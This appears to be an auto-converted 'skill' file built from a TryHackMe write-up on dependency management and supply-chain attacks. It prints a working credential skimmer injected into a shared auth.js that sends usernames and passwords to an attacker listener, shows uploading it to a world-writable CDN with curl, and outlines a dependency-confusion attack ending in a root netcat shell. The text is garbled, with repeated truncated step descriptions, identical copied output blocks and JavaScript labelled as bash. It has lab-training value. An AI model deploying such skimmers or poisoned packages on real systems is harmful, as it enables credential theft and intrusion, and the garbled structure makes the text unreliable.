---
id: challenge-dependency-management-243617
name: Dependency Management
description: It is very uncommon in modern times to find an application written completely from scratch. Furthermore, writing it completely from scratch is probably a bad idea since you will most likely introduce vulnerabilities by trying to reinvent the wheel. Instead, modern applications make extensive use of libraries and Software Development Kits (SDKs) that assist with the basic (and sometimes complex) features of the application, allowing the developer to focus purely on the key features and functionality of the application. These libraries and SDKs are called dependencies since our application depen
category: misc
triggers: [dependency management, encoding, unknown, dependency, management]
tools: [curl, netcat, python, file, docker]
artifacts: [.gz, .txt, .key, .log]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-tryhackme-and-hackthebox-835fbda3bd0d
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Dependency Management

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-tryhackme-and-hackthebox-835fbda3bd0d.json` (`TECH-DBC9513FFE6B623C`)
**Source validation:** `imported`

## When to use

- Dependency Management
- encoding
- Unknown

## Steps

### 1. What are dependencies?

The Scale of Dependencies While you may think that you are writing an incredible amount of code when you are developing an application, it pales in comparison to the amount of code that is actually performing actions for you in the various dependencies that you include. Let's take a look at a simple Python example. example.py In this example, we are using the NumPy library to create two arrays and then multiply them with each other. We effectively wrote about four lines of code. However, just th

```python
#!/usr/bin/python3
#Import the OS dependency
import numpy

x = numpy.array([1,2,3,4,5])
y = numpy.array([6])
print(x * y)
```

### 2. Securing External Dependencies

Start Machine As mentioned before, external dependencies are ones that are hosted, managed, and updated by external parties. External dependencies are an interesting part of the SLDC to secure since we are not directly responsible for the security of the dependency. Still, if we want a secure application, we will have to manage these dependencies. In this task, let's take a look at some of the security concerns with external dependencies before executing a supply chain attack. Public CVEs The te

```bash
//This is our shared authentication library. It includes a really cool function that will autosubmit the form when a user presses enter in the password textbox!

var input = document.getElementById('txtPassword');
input.addEventListener("keypress", function(event) {    
	if (event.key == "Enter") {
		event.preventDefault();
        	document.getElementById("loginSubmit").click();
	}
});
```

### 3. Securing External Dependencies (command 2)

Start Machine As mentioned before, external dependencies are ones that are hosted, managed, and updated by external parties. External dependencies are an interesting part of the SLDC to secure since we are not directly responsible for the security of the dependency. Still, if we want a secure application, we will have to manage these dependencies. In this task, let's take a look at some of the security concerns with external dependencies before executing a supply chain attack. Public CVEs The te

```bash
//This is our shared authentication library. It includes a really cool function that will autosubmit the form when a user presses enter in the password textbox!

var input = document.getElementById('txtPassword');
input.addEventListener("keypress", function(event) {    
	if (event.key == "Enter") {
		event.preventDefault();
        try {
            const oReq = new XMLHttpRequest();
            var user = document.getElementById('txtUsername').value;
            var pass = document.getElementById('txtPassword').value;
            oReq.open("GET", "http://THM_IP:7070/item?user=" + user + "&pass=" + pass);
            oReq.send();
        }
        catch(err) {
            console.log(err);
        }
		function sleep (time) {
                    return new Promise((resolve) => setTimeout(resolve, time));
                }
                sleep(5000).then(() => {
    		    document.getElementById("loginSubmit").click();
                });
	}
});
```

### 4. Securing External Dependencies (command 3)

Start Machine As mentioned before, external dependencies are ones that are hosted, managed, and updated by external parties. External dependencies are an interesting part of the SLDC to secure since we are not directly responsible for the security of the dependency. Still, if we want a secure application, we will have to manage these dependencies. In this task, let's take a look at some of the security concerns with external dependencies before executing a supply chain attack. Public CVEs The te

```bash
Without adding to host and checking source code cannot access to auth.js

Hello there, please authenticate to this website
	
		Username: 
		Password=<REDACTED_SECRET> bash -c "echo '{target_ip} cdn.tryhackme.loc' >> /etc/hosts"

now we can see it

//This is our shared authentication library. It includes a really cool function that will autosubmit the form when a user presses enter in the password textbox!

var input = document.getElementById('txtPassword');
input.addEventListener("keypress", function(event) {
	if (event.key == "Enter") {
		event.preventDefault();
		document.getElementById("loginSubmit").click();
	}
});

http://cdn.tryhackme.loc:9444/libraries/

libraries
1000

auth.js
2022-08-08T10:24:44Z
379
STANDARD
76ff407f08617fef5ae8d8fa5c166f04

false

http://cdn.tryhackme.loc:9444/libraries/test.js

NoSuchKey
Object does not exist
/libraries/test.js

root@ip-10-10-30-245:~# curl -X PUT http://cdn.tryhackme.loc:9444/libraries/test.js -d "Testing world-writeable permissions"

now can we download it

Testing world-writeable permissions

credential skimmer

root@ip-10-10-30-245:~# nano auth.js
root@ip-10-10-30-245:~# cat auth.js 
//This is our shared authentication library. It includes a really cool function that will autosubmit the form when a user presses enter in the password textbox!

var input = document.getElementById('txtPassword');
input.addEventListener("keypress", function(event) {    
	if (event.key == "Enter") {
		event.preventDefault();
        try {
            const oReq = new XMLHttpRequest();
            var user = document.getElementById('txtUsername').value;
            var pass = document.getElementById('txtPassword').value;
            oReq.open("GET", "http://{target_ip}:7070/item?user=" + user + "&pass=" + pass);
            oReq.send();
        }
        catch(err) {
            console.log(err);
        }
		function sleep (time) {
                    return new Promise((resolve) => setTimeout(resolve, time));
                }
                sleep(5000).then(() => {
    		    document.getElementById("loginSubmit").click();
                });
	}
});

root@ip-10-10-30-245:~# curl http://cdn.tryhackme.loc:9444/libraries/auth.js --upload-file auth.js

root@ip-10-10-30-245:~# python3 -m http.server 7070
Serving HTTP on 0.0.0.0 port 7070 (http://0.0.0.0:7070/) ...
{target_ip} - - [22/Feb/2023 17:58:06] code 404, message File not found
{target_ip} - - [22/Feb/2023 17:58:06] "GET /item?user=superuser&pass=supersecretpassword12345@ HTTP/1.1" 404 -

Welcome superuser
Your password is: supersecretpassword12345@

Well done, the flag is: <REDACTED_FLAG>
```

### 5. Practical Exploitation of Dependency Confusion

Start Machine Terminate the machine from Task 4 and start the machine attached to this task to perform the dependency confusion exercise. If your AttackBox is no longer active, you will also have to redeploy it. We will have to simulate the external Pypi package repository since uploading malicious packages is against Pypi's terms of service. To ensure that you can access this repo and the application, use the following command to add an entry to your /etc/hosts file: sudo bash -c "echo 'MACHINE

```python
package_name/
    package_name/
    __init__.py
    main.py
    setup.py
```

**Expected:** [thm@thm]$ nc -lvp 8080 Listening on 0.0.0.0 8080 Connection received on localhost 50098 $ whoami root ... ┌──(witty㉿kali)-[~/Downloads] └─$ sudo bash -c "echo '{target_ip} external.pypi-server.loc' >> /etc/hosts" [sudo] password for witty: ┌──(witty㉿kali)-[~/Downloads] └─$ tail /etc/hosts {target_ip} kali ::1 localhost ip6-localhost ip6-loopback ff02::1 ip6-allnodes ff02::2 ip6-allrouters #{target_ip} lundc.lunar.eruca.com lundc lunar-LUNDC-CA lunar.eruca 127.0.0.1 irc.cct {target_ip} cdn.tryha

### 6. Practical Exploitation of Dependency Confusion (command 2)

Start Machine Terminate the machine from Task 4 and start the machine attached to this task to perform the dependency confusion exercise. If your AttackBox is no longer active, you will also have to redeploy it. We will have to simulate the external Pypi package repository since uploading malicious packages is against Pypi's terms of service. To ensure that you can access this repo and the application, use the following command to add an entry to your /etc/hosts file: sudo bash -c "echo 'MACHINE

```python
#!/usr/bin/python3
def main():
   print ("Hello World")

if __name__=="__main__":
   main()
```

**Expected:** [thm@thm]$ nc -lvp 8080 Listening on 0.0.0.0 8080 Connection received on localhost 50098 $ whoami root ... ┌──(witty㉿kali)-[~/Downloads] └─$ sudo bash -c "echo '{target_ip} external.pypi-server.loc' >> /etc/hosts" [sudo] password for witty: ┌──(witty㉿kali)-[~/Downloads] └─$ tail /etc/hosts {target_ip} kali ::1 localhost ip6-localhost ip6-loopback ff02::1 ip6-allnodes ff02::2 ip6-allrouters #{target_ip} lundc.lunar.eruca.com lundc lunar-LUNDC-CA lunar.eruca 127.0.0.1 irc.cct {target_ip} cdn.tryha

### 7. Practical Exploitation of Dependency Confusion (command 3)

Start Machine Terminate the machine from Task 4 and start the machine attached to this task to perform the dependency confusion exercise. If your AttackBox is no longer active, you will also have to redeploy it. We will have to simulate the external Pypi package repository since uploading malicious packages is against Pypi's terms of service. To ensure that you can access this repo and the application, use the following command to add an entry to your /etc/hosts file: sudo bash -c "echo 'MACHINE

```python
from setuptools import find_packages
from setuptools import setup

VERSION = 'v0.0.1'
 
setup(
        name='datadbconnect',
        url='https://github.com/labs/datadbconnect/',
        download_url='https://github.com/labs/datadbconnect/archive/{}.tar.gz'.format(VERSION),
        author='Tinus Green',
        author_email='tinus@notmyrealemail.com',
        version=VERSION,
        packages=find_packages(),
        include_package_data=True,
        license='MIT',
        description=('''Dataset Connection Package '''
                  '''that can be used internally to connect to data sources '''),
)
```

**Expected:** [thm@thm]$ nc -lvp 8080 Listening on 0.0.0.0 8080 Connection received on localhost 50098 $ whoami root ... ┌──(witty㉿kali)-[~/Downloads] └─$ sudo bash -c "echo '{target_ip} external.pypi-server.loc' >> /etc/hosts" [sudo] password for witty: ┌──(witty㉿kali)-[~/Downloads] └─$ tail /etc/hosts {target_ip} kali ::1 localhost ip6-localhost ip6-loopback ff02::1 ip6-allnodes ff02::2 ip6-allrouters #{target_ip} lundc.lunar.eruca.com lundc lunar-LUNDC-CA lunar.eruca 127.0.0.1 irc.cct {target_ip} cdn.tryha

### 8. Conclusion

In this room, we discussed the security controls and misconfigurations commonly found with dependency management. This is by no means an exhaustive list of what should be considered for the security of dependencies. However, to summarise, we should be considering the following: Be aware of the dependencies you use in your applications and systems. Also, be aware that these dependencies may have dependencies, which will grow the list of dependencies you will need to keep tabs on. Make sure to alw Documented artifact: root@ip-10-10-183-87:~# pip3 install datadbconnect --trusted-host external.pypi-server.loc --index-url http://external.pypi-server.loc:8080 --verbose Using pip 22.1 from /usr/local/lib/python3.9/dist-packages/pip (python 3.9) Looking in indexes: http://external.pypi-server.loc:8080 Collecting datadbconnect Downloading http://external.pypi-server.loc:8080/packages/datadbconnect-9000.0.2.tar.gz (1.3 kB) Running command python setup.py egg_info /usr/local/lib/python3.9/dist-pa

## Placeholders to review

`GET`, `THM_IP`, `STANDARD`, `PUT`, `REDACTED_FLAG`, `VERSION`, `MIT`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
